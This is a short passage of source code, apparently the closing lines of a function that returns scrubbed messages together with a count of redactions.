    return next!
  })
  return { messages: scrubbed, redactedCount: total }
}
